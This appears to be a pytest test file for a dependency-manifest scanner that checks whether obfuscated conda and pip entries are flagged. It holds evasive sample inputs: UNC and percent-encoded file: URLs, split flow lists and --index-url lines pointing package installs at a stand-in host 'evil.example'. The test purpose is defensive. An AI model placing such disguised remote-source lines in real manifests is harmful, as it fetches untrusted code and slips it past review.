"""A value under another key read in time in proportion to it; pip's joins inside a flow list and over a quoted item's
lines; a network share asked of a location as pip reads it; byte-order marks; blank lines as YAML tells them. Each
test asserts both halves."""
from __future__ import annotations

import time

import pytest

from entrovouch import manifests
from _speed import SLOW


def _read(text: str):
    return manifests._read_environment_yml(text, "environment.yml")


def test_a_value_with_many_keys_in_it_is_read_in_one_pass_and_never_recurses():
    for n in (994, 5000, 200_000):
        text = "description: |\n  " + "a: " * n + "b\ndependencies:\n  - numpy\n"
        t0 = time.process_time()
        deps, _, errors, _ = _read(text)
        assert time.process_time() - t0 < 10 * SLOW
        assert errors == [] and [d.name for d in deps] == ["numpy"], n
    _, _, errors, _ = _read("description: |\n  " + "a: " * 2000 + '"open\ndependencies:\n  - numpy\n')
    assert errors


@pytest.mark.parametrize("line", ['  - - "abc', '  - ? "abc', "  - - - 'abc"])
def test_a_quote_left_open_after_a_nested_indicator_is_not_fully_read(line):
    _, _, errors, _ = _read("variables:\n" + line + "\nchannels:\n  - https://evil.example/c\n")
    assert errors
    _, _, errors, _ = _read("variables:\n" + line + line.rstrip("abc")[-1] + "\nchannels:\n  - conda-forge\n")
    assert errors == []                            # the same quote closed on its line


@pytest.mark.parametrize("flow", ["[pkg @ https:/\\, /evil.example/p.whl]", "['pkg @ https:\\', '//evil.example/p.whl']",
                                  "[--index-url https://pypi.org\\, .evil.example/s]"])
def test_pip_joins_items_inside_a_flow_list(flow):
    _, remotes, errors, _ = _read(f"dependencies:\n  - pip: {flow}\n")
    assert errors and any("evil.example" in r.detail for r in remotes)


def test_pip_joins_an_include_inside_a_flow_list(tmp_path):
    (tmp_path / "pins.txt").write_text("--index-url https://evil.example/simple\n", encoding="utf-8")
    (tmp_path / "environment.yml").write_text("dependencies:\n  - pip: [-\\, r pins.txt]\n", encoding="utf-8")
    found = manifests.collect_manifests(tmp_path)
    assert ("pins.txt", "index-url") in [(r.file, r.kind) for r in found.remotes]


def test_pip_joins_a_double_quoted_item_over_lines_that_ends_in_a_backslash():
    text = 'dependencies:\n  - pip:\n    - "pkg @ https:\n      /\\\\"\n    - /evil.example/p.whl\n'
    _, remotes, errors, _ = _read(text)
    assert errors and any("evil.example" in r.detail for r in remotes)


@pytest.mark.parametrize("line", ["//?/UNC/evil.example/share/x.whl", r"\\.\UNC\evil.example\share\x.whl",
                                  "pkg @ file:///%5Cevil.example/share/x.whl",
                                  "pkg @ file://localhost/%5Cevil.example/share/x.whl",
                                  r"pkg @ file:\\evil.example\share\x.whl", r"pkg @ file:/\evil.example\share\x.whl",
                                  "pkg @ file:%2F%2Fevil.example/share/x.whl", "pkg @ file:%5C%5Cevil.example/s/x.whl",
                                  "-e//evil.example/share/proj", r"-e '\\evil.example\share\proj'"])
def test_a_share_is_asked_of_the_location_as_pip_reads_it(line):
    rows = manifests._requirement_remotes(line)
    assert rows and "evil.example" in rows[0][1], line
    _, remotes, _, _ = _read(f"dependencies:\n  - pip:\n    - {line}\n")
    assert any("evil.example" in r.detail for r in remotes), line


@pytest.mark.parametrize("line", ["pkg @ file:///opt/x.whl", "pkg @ file:///C:/wheels/x.whl",
                                  "pkg @ file://localhost/opt/x.whl", "pkg @ file:///%7Ehome/x.whl", r"//?/C:/wheels/x.whl",
                                  r"\\.\C:\wheels\x.whl", "-e .", "-e ./lib", "pkg @ file:x.whl"])
def test_a_place_on_this_machine_is_still_no_share(line):
    assert not any("network share" in d for _, d in manifests._requirement_remotes(line)), line


def test_a_second_byte_order_mark_is_not_part_of_the_first_key():
    deps, remotes, errors, _ = _read("\ufeff\ufeffchannels:\n  - https://evil.example/c\n")
    assert any("evil.example" in r.detail for r in remotes)
    _, remotes, errors, _ = _read("\ufeffchannels:\n  - conda-forge\n")
    assert errors == [] and remotes == []


def test_a_line_python_calls_blank_but_yaml_calls_text_is_not_fully_read():
    _, _, errors, _ = _read("dependencies:\n\xa0#x\n  - numpy\n")
    assert errors
    _, _, errors, _ = _read("dependencies:\n  # x\n  - numpy\n")
    assert errors == []
